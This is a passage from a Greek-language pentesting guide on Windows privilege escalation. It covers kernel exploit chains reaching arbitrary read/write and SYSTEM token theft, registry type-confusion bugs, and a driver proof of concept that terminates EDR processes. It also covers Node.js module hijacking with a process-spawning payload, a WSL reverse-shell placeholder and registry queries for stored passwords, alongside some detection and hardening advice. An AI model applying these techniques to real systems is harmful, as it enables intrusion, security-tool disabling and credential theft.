Ορισμένες αλυσίδες LPE του πυρήνα των Windows μπορούν να συνδυάσουν δύο σφάλματα, καθένα από τα οποία είναι ανεπαρκές από μόνο του: μια **συνθήκη ανταγωνισμού στον κύκλο ζωής ασφαλούς ως προς την ακύρωση ουράς** , η οποία αποδεσμεύει ένα αίτημα/CBD ενώ το κλείδωμα της ουράς παραμένει δεσμευμένο, και μια **διαρροή δεδομένων λόγω απελευθέρωσης του κλειδώματος πριν από την αντιγραφή** , η οποία αποκαλύπτει μια αποδεσμευμένη εκχώρηση paged pool κατά την εκτέλεση του `RtlCopyToUser`.<sup>[[29]](#references)</sup>

Σημειώσεις ελέγχου και εκμετάλλευσης:

- **Αποδέσμευση ενώ διατηρείται το κλείδωμα + ακύρωση στη συνέχεια**: αναζητήστε μια διαδρομή επιτυχίας που εκτελεί **Acquire -> CompleteRequest/free -> Release** , ενώ η διαδρομή ακύρωσης εκτελεί **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo**. Αν η διαδρομή επιτυχίας φτάσει στα `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` πριν από την απελευθέρωση του κλειδώματος CBDQ/CSQ, ένα νήμα που έχει μπλοκαριστεί στο `NtCancelIoFileEx -> IopCsqCancelRoutine` μπορεί να συνεχίσει αργότερα και να περάσει ένα αποδεσμευμένο `PFLT_CALLBACK_DATA` πίσω στην επανάκληση αφαίρεσης του προγράμματος οδήγησης.
- **Ανακτήστε το αποδεσμευμένο αντικείμενο ουράς** με μια ελεγχόμενη από τον εισβολέα εκχώρηση paged pool ίδιου μεγέθους. Οι καταχωρίσεις ουράς δεδομένων του `NPFS` είναι χρήσιμες, επειδή το περιεχόμενο και το μέγεθός τους είναι ελεγχόμενα και μπορείτε αργότερα να τις εξετάσετε με λειτουργίες ανάγνωσης/προεπισκόπησης σωλήνα. Αν το αποδεσμευμένο αντικείμενο περιέχει συνδέσμους λίστας, αντικαταστήστε τους με μια **κυκλική λίστα πλαστών κόμβων αιτημάτων στη μνήμη χρήστη** , ώστε το πρόγραμμα οδήγησης να επεξεργάζεται επανειλημμένα δομές αιτημάτων που ορίζει ο εισβολέας, αντί να τερματίζει στην αρχική κεφαλή της λίστας.
- **Αναβαθμίστε μια προβλέψιμη εγγραφή**: αν το πλαστό αίτημα ανακατευθύνει έναν ένθετο δείκτη περιβάλλοντος που χρησιμοποιείται στις εγγραφές λογιστικής (χρονικές σημάνσεις / QPC / πεδία παρακείμενα στον μετρητή αναφορών), ίσως αποκτήσετε εγγραφή στον πυρήνα **με ελεγχόμενη διεύθυνση αλλά όχι ελεγχόμενη τιμή** . Σε αυτή την περίπτωση, στοχεύστε το πεδίο **length/size** ενός αντικειμένου pool που έχει δημιουργηθεί μέσω spray αντί για έναν τελικό δείκτη κώδικα/δεδομένων και, στη συνέχεια, απαριθμήστε το spray μέχρι το αλλοιωμένο αντικείμενο να προκαλέσει μια **ανάγνωση εκτός ορίων από paged pool**.
- **Μοτίβο διαρροής με δυνατότητα race**: κάθε κλήση συστήματος που κάνει `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` είναι ισχυρός υποψήφιος. Η αξιοπιστία βελτιώνεται όταν ο εισβολέας μπορεί να αυξήσει το μέγεθος του αντιγραμμένου buffer (για παράδειγμα, προσθέτοντας πολλές καταχωρίσεις λίστας/πόρων που αυξάνουν το τελικό μέγεθος εκχώρησης του serializer), επειδή η μεγαλύτερη αντιγραφή διευρύνει το χρονικό παράθυρο αντικατάστασης χωρίς απαραίτητα να προκαλεί κατάρρευση του μηχανήματος.
- **Στόχοι αναπλήρωσης με πολλούς δείκτες**: οι πίνακες καταχωρισμένων buffer του **I/O ring** των Windows είναι εξαιρετικοί στόχοι διαρροής, επειδή το μέγεθός τους στο paged pool ελέγχεται από τον εισβολέα (`8 * regBufferCnt`) και κάθε στοιχείο είναι ένας δείκτης πυρήνα προς ένα `_IOP_MC_BUFFER_ENTRY`. Διαρρεύστε έναν από αυτούς τους πίνακες, ανακτήστε το περιβάλλον `IORING_OBJECT` και, στη συνέχεια, αλλοιώστε τα **`RegBuffers`** και **`RegBuffersCount`** , ώστε οι επόμενες λειτουργίες I/O ring να χρησιμοποιούν καταχωρίσεις κατασκευασμένες από τον εισβολέα και να παρέχουν αυθαίρετη ανάγνωση/εγγραφή στον πυρήνα. Αν η μόνη διαθέσιμη εγγραφή σάς δίνει ένα σταθερό byte (για παράδειγμα από το `KUSER_SHARED_DATA+0x14`), χρησιμοποιήστε **επικαλυπτόμενες μη ευθυγραμμισμένες εγγραφές** για να δημιουργήσετε έναν δείκτη χώρου χρήστη με επαναλαμβανόμενα byte, όπως `0x0101010101010101`, και αντιστοιχίστε τον με το `VirtualAlloc`, και τοποθετήστε εκεί τον κατασκευασμένο πίνακα καταχωρισμένων buffer.<sup>[[30]](#references)</sup>

Χρήσιμες ενδείξεις για τον εντοπισμό σφαλμάτων:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Μόλις αποκτήσετε αυθαίρετη ανάγνωση/εγγραφή στον πυρήνα μέσω του αλλοιωμένου I/O ring, υποκλέψτε ένα διακριτικό SYSTEM ακολουθώντας την τυπική διαδικασία μετά την απόκτηση της πρωταρχικής δυνατότητας:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>Πρωταρχικές δυνατότητες αλλοίωσης μνήμης κυψέλης μητρώου

Οι σύγχρονες ευπάθειες κυψελών μητρώου επιτρέπουν τη διαμόρφωση ντετερμινιστικών διατάξεων μνήμης, την κατάχρηση εγγράψιμων απογόνων των HKLM/HKU και τη μετατροπή αλλοίωσης μεταδεδομένων σε υπερχειλίσεις paged pool πυρήνα χωρίς προσαρμοσμένο πρόγραμμα οδήγησης. Μάθετε εδώ ολόκληρη την αλυσίδα:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>Σύγχυση τύπου άμεσης λειτουργίας του `RtlQueryRegistryValues` μέσω διαδρομών που ελέγχει ο εισβολέας

Ορισμένα προγράμματα οδήγησης δέχονται μια διαδρομή μητρώου από τον χώρο χρήστη, ελέγχουν μόνο ότι είναι έγκυρη συμβολοσειρά UTF-16 και, στη συνέχεια, καλούν το `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` με `RTL_QUERY_REGISTRY_DIRECT` και προορισμό μια βαθμωτή τιμή στη στοίβα, όπως η `int readValue`. Αν λείπει το `RTL_QUERY_REGISTRY_TYPECHECK`, το `EntryContext` ερμηνεύεται σύμφωνα με τον **πραγματικό** τύπο του μητρώου, όχι σύμφωνα με τον τύπο που ανέμενε ο προγραμματιστής.

Αυτό δημιουργεί δύο χρήσιμες πρωταρχικές δυνατότητες:<sup>[[24]](#references)[[25]](#references)</sup>

- **Παραπλανημένος μεσάζων / oracle**: μια απόλυτη διαδρομή `\Registry\...` που ελέγχει ο χρήστης επιτρέπει στο πρόγραμμα οδήγησης να ερωτά κλειδιά που επιλέγει ο εισβολέας, να αποκαλύπτει την ύπαρξή τους μέσω κωδικών επιστροφής/καταγραφών και, μερικές φορές, να διαβάζει τιμές στις οποίες ο καλών δεν θα μπορούσε να έχει άμεση πρόσβαση.
- **Αλλοίωση μνήμης πυρήνα**: ένας προορισμός βαθμωτής τιμής, όπως το `&readValue`, ερμηνεύεται εσφαλμένα ως `REG_QWORD`, `UNICODE_STRING` ή buffer δυαδικών δεδομένων καθορισμένου μεγέθους, ανάλογα με τον τύπο της τιμής μητρώου.

Πρακτικές σημειώσεις για την εκμετάλλευση:

- **Μετριασμός στα Windows 8 και νεότερα**: αν το ερώτημα αφορά μια **μη έμπιστη κυψέλη μητρώου** με `RTL_QUERY_REGISTRY_DIRECT`, αλλά χωρίς `RTL_QUERY_REGISTRY_TYPECHECK`, οι κλήσεις από τον πυρήνα προκαλούν κατάρρευση με `KERNEL_SECURITY_CHECK_FAILURE (0x139)`. Για να διατηρήσετε τη δυνατότητα εκμετάλλευσης, αναζητήστε **κλειδιά εγγράψιμα από τον εισβολέα μέσα σε έμπιστες κυψέλες συστήματος** αντί να προετοιμάζετε τιμές στο `HKCU`.
- **Προετοιμασία σε έμπιστη κυψέλη**: χρησιμοποιήστε το NtObjectManager για να απαριθμήσετε τους εγγράψιμους απογόνους του `\Registry\Machine` και εκτελέστε ξανά τη σάρωση με ένα διπλότυπο διακριτικό **χαμηλής ακεραιότητας** , ώστε να εντοπίσετε κλειδιά προσβάσιμα από περιβάλλοντα sandbox:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: μια άμεση εγγραφή 8 byte σε ένα `int` 4 byte αλλοιώνει γειτονικά δεδομένα της στοίβας και μπορεί να αντικαταστήσει εν μέρει έναν κοντινό δείκτη callback/συνάρτησης.
- **`REG_SZ` / `REG_EXPAND_SZ`**: στην άμεση λειτουργία, το `EntryContext` πρέπει να δείχνει σε ένα `UNICODE_STRING`. Αν ο κώδικας φορτώσει πρώτα ένα `REG_DWORD` που ελέγχει ο εισβολέας σε μια βαθμωτή τιμή της στοίβας και στη συνέχεια επαναχρησιμοποιήσει το ίδιο buffer για ανάγνωση συμβολοσειράς, ο εισβολέας ελέγχει τα `Length`/`MaximumLength` και επηρεάζει εν μέρει τον δείκτη `Buffer`, αποκτώντας έτσι μια εγγραφή στον πυρήνα που ελέγχεται μερικώς.
- **`REG_BINARY`**: για μεγάλα δυαδικά δεδομένα, η άμεση λειτουργία αντιμετωπίζει το πρώτο `LONG` στο `EntryContext` ως προσημασμένο μέγεθος buffer. Αν μια προηγούμενη ανάγνωση `REG_DWORD` αφήσει μια **αρνητική** τιμή ελεγχόμενη από τον εισβολέα στην επαναχρησιμοποιούμενη βαθμωτή μεταβλητή, το επόμενο ερώτημα `REG_BINARY` αντιγράφει απευθείας τα byte του εισβολέα σε γειτονικές θέσεις της στοίβας, κάτι που συχνά αποτελεί τον ευκολότερο τρόπο για πλήρη αντικατάσταση ενός δείκτη callback.

Ισχυρό μοτίβο για αναζήτηση: **ετερογενείς αναγνώσεις μητρώου στην ίδια μεταβλητή της στοίβας χωρίς επαναρχικοποίησή της**. Κάντε grep για `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, επαναχρησιμοποιούμενους δείκτες `EntryContext` και διαδρομές κώδικα στις οποίες η πρώτη ανάγνωση μητρώου καθορίζει αν θα πραγματοποιηθεί δεύτερη ανάγνωση.

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>Εκμετάλλευση της απουσίας του FILE_DEVICE_SECURE_OPEN σε αντικείμενα συσκευών (LPE + τερματισμός EDR)

Ορισμένα υπογεγραμμένα προγράμματα οδήγησης τρίτων δημιουργούν το αντικείμενο συσκευής τους με ισχυρό SDDL μέσω του IoCreateDeviceSecure, αλλά παραλείπουν να ορίσουν το FILE_DEVICE_SECURE_OPEN στο DeviceCharacteristics. Χωρίς αυτήν τη σημαία, η ασφαλής DACL δεν επιβάλλεται όταν η συσκευή ανοίγεται μέσω διαδρομής που περιέχει ένα επιπλέον στοιχείο, επιτρέποντας σε κάθε μη προνομιούχο χρήστη να αποκτήσει λαβή χρησιμοποιώντας μια διαδρομή χώρου ονομάτων όπως:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\aάτι
- \\ .\\amsdk\\anyfile (από πραγματικό περιστατικό)

Μόλις ένας χρήστης μπορέσει να ανοίξει τη συσκευή, μπορεί να εκμεταλλευτεί τα προνομιούχα IOCTL που εκθέτει το πρόγραμμα οδήγησης για κλιμάκωση προνομίων (LPE) και παραποίηση. Παραδείγματα δυνατοτήτων που έχουν παρατηρηθεί στην πράξη:
- Επιστροφή λαβών πλήρους πρόσβασης σε αυθαίρετες διεργασίες (κλοπή διακριτικού / κέλυφος SYSTEM μέσω DuplicateTokenEx/CreateProcessAsUser).
- Απεριόριστη ανάγνωση/εγγραφή ακατέργαστου δίσκου (παραποίηση εκτός σύνδεσης, τεχνάσματα για διατήρηση πρόσβασης κατά την εκκίνηση).
- Τερματισμός αυθαίρετων διεργασιών, συμπεριλαμβανομένων των Protected Process/Light (PP/PPL), επιτρέποντας τον τερματισμό AV/EDR από τον χώρο χρήστη μέσω του πυρήνα.

Ελάχιστο μοτίβο PoC (λειτουργία χρήστη):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Μέτρα μετριασμού για προγραμματιστές
- Ορίζετε πάντα το FILE_DEVICE_SECURE_OPEN κατά τη δημιουργία αντικειμένων συσκευών που προορίζονται να περιορίζονται από DACL.
- Επικυρώνετε το περιβάλλον του καλούντος για προνομιούχες λειτουργίες. Προσθέστε ελέγχους PP/PPL πριν επιτρέψετε τον τερματισμό διεργασιών ή την επιστροφή λαβών.
- Περιορίστε τα IOCTL (μάσκες πρόσβασης, METHOD_*, επικύρωση εισόδου) και εξετάστε το ενδεχόμενο μοντέλων με μεσολαβητή αντί για απευθείας προνόμια πυρήνα.

Ιδέες ανίχνευσης για αμυνόμενους
- Παρακολουθείτε τα ανοίγματα ύποπτων ονομάτων συσκευών από τη λειτουργία χρήστη (π.χ., \\ .\\amsdk*) και συγκεκριμένες ακολουθίες IOCTL που υποδηλώνουν κατάχρηση.
- Εφαρμόστε τη λίστα αποκλεισμού ευάλωτων προγραμμάτων οδήγησης της Microsoft (HVCI/WDAC/Smart App Control) και διατηρείτε τις δικές σας λίστες επιτρεπόμενων/αποκλεισμένων.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>Παραβίαση DLL μέσω PATH

Αν έχετε **δικαιώματα εγγραφής σε φάκελο που βρίσκεται στο PATH** , ίσως μπορέσετε να παραβιάσετε ένα DLL που φορτώνεται από μια διεργασία και να **κλιμακώσετε τα προνόμιά σας**.<sup>[[2]](#references)</sup>

Ελέγξτε τα δικαιώματα όλων των φακέλων που περιλαμβάνονται στο PATH:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Για περισσότερες πληροφορίες σχετικά με την εκμετάλλευση αυτού του ελέγχου:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>Παραβίαση της επίλυσης λειτουργικών μονάδων Node.js / Electron μέσω του `C:\node_modules`

Πρόκειται για παραλλαγή της **ανεξέλεγκτης διαδρομής αναζήτησης των Windows** , η οποία επηρεάζει εφαρμογές **Node.js** και **Electron** όταν εκτελούν μια γυμνή εισαγωγή, όπως `require("foo")`, και η αναμενόμενη λειτουργική μονάδα **λείπει**.<sup>[[20]](#references)</sup>

Το Node επιλύει πακέτα ανεβαίνοντας στη δενδρική δομή καταλόγων και ελέγχοντας τους φακέλους `node_modules` σε κάθε γονικό κατάλογο. Στα Windows, αυτή η αναζήτηση μπορεί να φτάσει στη ρίζα της μονάδας δίσκου, οπότε μια εφαρμογή που εκκινείται από το `C:\Users\Administrator\project\app.js` μπορεί τελικά να αναζητήσει:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

Αν ένας **χρήστης με χαμηλά δικαιώματα** μπορεί να δημιουργήσει το `C:\node_modules`, μπορεί να τοποθετήσει εκεί ένα κακόβουλο `foo.js` (ή έναν φάκελο πακέτου) και να περιμένει μέχρι μια **διεργασία Node/Electron με υψηλότερα δικαιώματα** να προσπαθήσει να επιλύσει την εξάρτηση που λείπει. Το ωφέλιμο φορτίο εκτελείται στο πλαίσιο ασφαλείας της διεργασίας-θύματος, επομένως αυτό αποτελεί **LPE** όποτε ο στόχος εκτελείται ως διαχειριστής, από προγραμματισμένη εργασία με αυξημένα δικαιώματα ή από περιτύλιγμα υπηρεσίας, ή από εφαρμογή επιφάνειας εργασίας με αυξημένα δικαιώματα που εκκινείται αυτόματα.

Αυτό είναι ιδιαίτερα συνηθισμένο όταν:

- μια εξάρτηση δηλώνεται στο `optionalDependencies`<sup>[[22]](#references)</sup>
- μια βιβλιοθήκη τρίτου μέρους περικλείει το `require("foo")` σε `try/catch` και συνεχίζει σε περίπτωση αποτυχίας
- ένα πακέτο αφαιρέθηκε από τις εκδόσεις παραγωγής, παραλείφθηκε κατά τη συσκευασία ή δεν εγκαταστάθηκε
- το ευάλωτο `require()` βρίσκεται βαθιά μέσα στο δέντρο εξαρτήσεων και όχι στον κώδικα της κύριας εφαρμογής

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>Εντοπισμός ευάλωτων στόχων

Χρησιμοποιήστε το **Procmon** για να επιβεβαιώσετε τη διαδρομή επίλυσης:<sup>[[23]](#references)</sup>

- Φιλτράρετε κατά `Process Name` = εκτελέσιμο αρχείο-στόχος (`node.exe`, το εκτελέσιμο αρχείο της εφαρμογής Electron ή τη διεργασία περιτυλίγματος)
- Φιλτράρετε κατά `Path` `contains` `node_modules`
- Εστιάστε στο `NAME NOT FOUND` και στο τελευταίο επιτυχές άνοιγμα κάτω από το `C:\node_modules`

Χρήσιμα μοτίβα για ανασκόπηση κώδικα σε αποσυσκευασμένα αρχεία `.asar` ή στον πηγαίο κώδικα εφαρμογών:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>Εκμετάλλευση

1. Εντοπίστε το **όνομα του πακέτου που λείπει** μέσω του Procmon ή από την ανασκόπηση του πηγαίου κώδικα.
2. Δημιουργήστε τον κατάλογο αναζήτησης στη ρίζα, αν δεν υπάρχει ήδη:

```powershell
mkdir C:\node_modules
```

3. Τοποθετήστε μια λειτουργική μονάδα με το ακριβώς αναμενόμενο όνομα:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Ενεργοποιήστε την εφαρμογή-θύμα. Αν η εφαρμογή επιχειρήσει `require("foo")` και η νόμιμη λειτουργική μονάδα απουσιάζει, το Node μπορεί να φορτώσει το `C:\node_modules\foo.js`.

Παραδείγματα από τον πραγματικό κόσμο προαιρετικών λειτουργικών μονάδων που λείπουν και ταιριάζουν σε αυτό το μοτίβο είναι τα `bluebird` και `utf-8-validate`, αλλά το **τέχνασμα** είναι το επαναχρησιμοποιήσιμο στοιχείο: εντοπίστε οποιαδήποτε **γυμνή εισαγωγή που λείπει** και την οποία θα επιχειρήσει να επιλύσει μια προνομιούχα διεργασία Node/Electron στα Windows.

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>Ιδέες για εντοπισμό και ενίσχυση της ασφάλειας

- Δημιουργήστε ειδοποίηση όταν ένας χρήστης δημιουργεί το `C:\node_modules` ή γράφει εκεί νέα αρχεία/πακέτα `.js`.
- Αναζητήστε διεργασίες υψηλής ακεραιότητας που διαβάζουν από το `C:\node_modules\*`.
- Συμπεριλάβετε όλες τις εξαρτήσεις χρόνου εκτέλεσης στην παραγωγή και ελέγξτε τη χρήση του `optionalDependencies`.
- Ελέγξτε τον κώδικα τρίτων για μοτίβα σιωπηλής παράλειψης σφαλμάτων όπως το `try { require("...") } catch {}`.
- Απενεργοποιήστε τους προαιρετικούς ελέγχους, αν το υποστηρίζει η βιβλιοθήκη (για παράδειγμα, ορισμένες εγκαταστάσεις του `ws` μπορούν να αποφύγουν τον έλεγχο για το παλαιού τύπου `utf-8-validate` με το `WS_NO_UTF_8_VALIDATE=1`).

## <span class="translation-source-anchor" id="network"></span>Δίκτυο

### <span class="translation-source-anchor" id="shares"></span>Κοινόχρηστα στοιχεία

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>Αρχείο hosts

Ελέγξτε αν υπάρχουν άλλοι γνωστοί υπολογιστές καταχωρισμένοι με στατικές εγγραφές στο αρχείο hosts

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>Διεπαφές δικτύου και DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>Ανοιχτές θύρες

Ελέγξτε για **περιορισμένες υπηρεσίες** από το εξωτερικό

```bash
netstat -ano #Opened ports?
```

Για έναν τοπικό ακροατή, συσχετίστε το PID του με τον κάτοχο της διεργασίας, τη διαδρομή του εκτελέσιμου αρχείου και κάθε υπηρεσία ή προγραμματισμένη εργασία που τον εκκινεί. Μια υπηρεσία απομακρυσμένου ελέγχου μπορεί να παρέχει πρόσβαση ως ο χρήστης της επιφάνειας εργασίας της μόνο αν το επιτρέπουν οι έλεγχοι ταυτοποίησης και εντολών της. Μια προσαρμοσμένη εφαρμογή TCP που εκτελείται με λογαριασμό υψηλότερων προνομίων αποτελεί ξεχωριστό στόχο ελέγχου: ο ακροατής και η διαδρομή του δυαδικού αρχείου είναι ενδείξεις για παθητική διερεύνηση, ενώ μια διαδρομή εκμετάλλευσης μέσω αλλοίωσης μνήμης που απαιτεί ταυτοποίηση προϋποθέτει ανάλυση του συγκεκριμένου δυαδικού αρχείου και των εισόδων στις οποίες είναι δυνατή η πρόσβαση. Αν μια εκτεθειμένη θύρα φαίνεται να ανήκει σε διεργασία συστήματος, συγκρίνετέ την με το [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface) πριν αποδώσετε την υπηρεσία υποστήριξης σε αυτήν· ένας κανόνας προώθησης από μόνος του δεν αποδεικνύει ότι ο προορισμός είναι προσβάσιμος ή ευάλωτος.

### <span class="translation-source-anchor" id="routing-table"></span>Πίνακας δρομολόγησης

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>Πίνακας ARP

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>Κανόνες τείχους προστασίας

[**Δείτε αυτήν τη σελίδα για εντολές σχετικές με το τείχος προστασίας**](../basic-cmd-for-pentesters.md#firewall) **(λίστα κανόνων, δημιουργία κανόνων, απενεργοποίηση κ.λπ.)**

Περισσότερες[ εντολές για απαρίθμηση δικτύου εδώ](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Υποσύστημα Windows για Linux (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

Το δυαδικό αρχείο `bash.exe` βρίσκεται επίσης στο `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`

Αν αποκτήσετε πρόσβαση ως χρήστης root, μπορείτε να ακούτε σε οποιαδήποτε θύρα (την πρώτη φορά που χρησιμοποιείτε το `nc.exe` για ακρόαση σε μια θύρα, θα εμφανιστεί γραφικό παράθυρο που θα σας ρωτήσει αν θα επιτρέπεται στο `nc` η πρόσβαση μέσω του τείχους προστασίας).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Για να ξεκινήσετε εύκολα το bash ως root, μπορείτε να δοκιμάσετε το `--default-user root`

Μπορείτε να εξερευνήσετε το σύστημα αρχείων του `WSL` στον φάκελο `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\`

Το Linux `root` μέσα στο WSL δεν παρέχει από μόνο του δικαιώματα διαχειριστή των Windows. Αν η τρέχουσα ταυτότητα των Windows μπορεί να διαβάσει το σύστημα αρχείων μιας διανομής, ελέγξτε τα αρχεία ιστορικού του κελύφους (συμπεριλαμβανομένου του `/root/.bash_history`) για εντολές στις οποίες ενδέχεται να έχουν καταγραφεί διαπιστευτήρια· για την κλιμάκωση απαιτείται έγκυρος λογαριασμός με υψηλότερα προνόμια και επιτρεπόμενη μέθοδος ελέγχου ταυτότητας. Η διάταξη `LocalState\rootfs` αφορά παλαιότερες εγκαταστάσεις WSL· το WSL 2 συνήθως αποθηκεύει τη διανομή σε έναν [εικονικό δίσκο `ext4.vhdx`](https://learn.microsoft.com/en-us/windows/wsl/disk-space), επομένως πρώτα εντοπίστε την πραγματική διανομή και τη διαδρομή αποθήκευσης. Αποφύγετε την εμφάνιση του περιεχομένου του ιστορικού κατά την αυτοματοποιημένη απαρίθμηση.

## <span class="translation-source-anchor" id="windows-credentials"></span>Διαπιστευτήρια Windows

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Διαπιστευτήρια Winlogon

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

Θεωρήστε τα `DefaultUserName` και `DefaultDomainName` ως στοιχεία πλαισίου του λογαριασμού, όχι ως διαπιστευτήρια. Μια μη κενή τιμή `DefaultPassword` ή `AltDefaultPassword` αποτελεί εύρημα απλού κειμένου στο μητρώο. Αν το `AutoAdminLogon=1` είναι ενεργό, αλλά δεν είναι αναγνώσιμος κανένας κωδικός πρόσβασης απλού κειμένου, αυτό αποτελεί μόνο ένδειξη: το [Sysinternals Autologon μπορεί να αποθηκεύει τον κωδικό πρόσβασης ως μυστικό LSA](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), και οι συνήθεις αναγνώσεις του μητρώου δεν αποδεικνύουν αν υπάρχει αυτό το μυστικό ή αν μπορεί να ανακτηθεί. Ελέγξτε τα δικαιώματα πρόσβασης και την πραγματική διαμόρφωση σύνδεσης πριν αναφέρετε έκθεση διαπιστευτηρίων.

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>Διαχείριση διαπιστευτηρίων / θησαυροφυλάκιο των Windows

Από [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
Το Windows Vault αποθηκεύει διαπιστευτήρια χρηστών για διακομιστές, ιστότοπους και άλλα προγράμματα, τα οποία μπορούν να χρησιμοποιηθούν από τα **Windows** για να **συνδέουν αυτόματα τους χρήστες**. Αρχικά, μπορεί να φαίνεται ότι οι χρήστες μπορούν να αποθηκεύουν διαπιστευτήρια για ιστότοπους όπως το Facebook, το Twitter ή το Gmail και να συνδέονται αυτόματα μέσω των προγραμμάτων περιήγησης, αλλά αυτό δεν ισχύει.

Το Windows Vault αποθηκεύει διαπιστευτήρια με τα οποία τα Windows μπορούν να συνδέουν αυτόματα τους χρήστες, πράγμα που σημαίνει ότι οποιαδήποτε **εφαρμογή των Windows που χρειάζεται διαπιστευτήρια για πρόσβαση σε έναν πόρο** (διακομιστή ή ιστότοπο) **μπορεί να χρησιμοποιήσει αυτήν τη Διαχείριση διαπιστευτηρίων** και το Windows Vault και να αξιοποιήσει τα παρεχόμενα διαπιστευτήρια, αντί οι χρήστες να πληκτρολογούν κάθε φορά το όνομα χρήστη και τον κωδικό πρόσβασης.

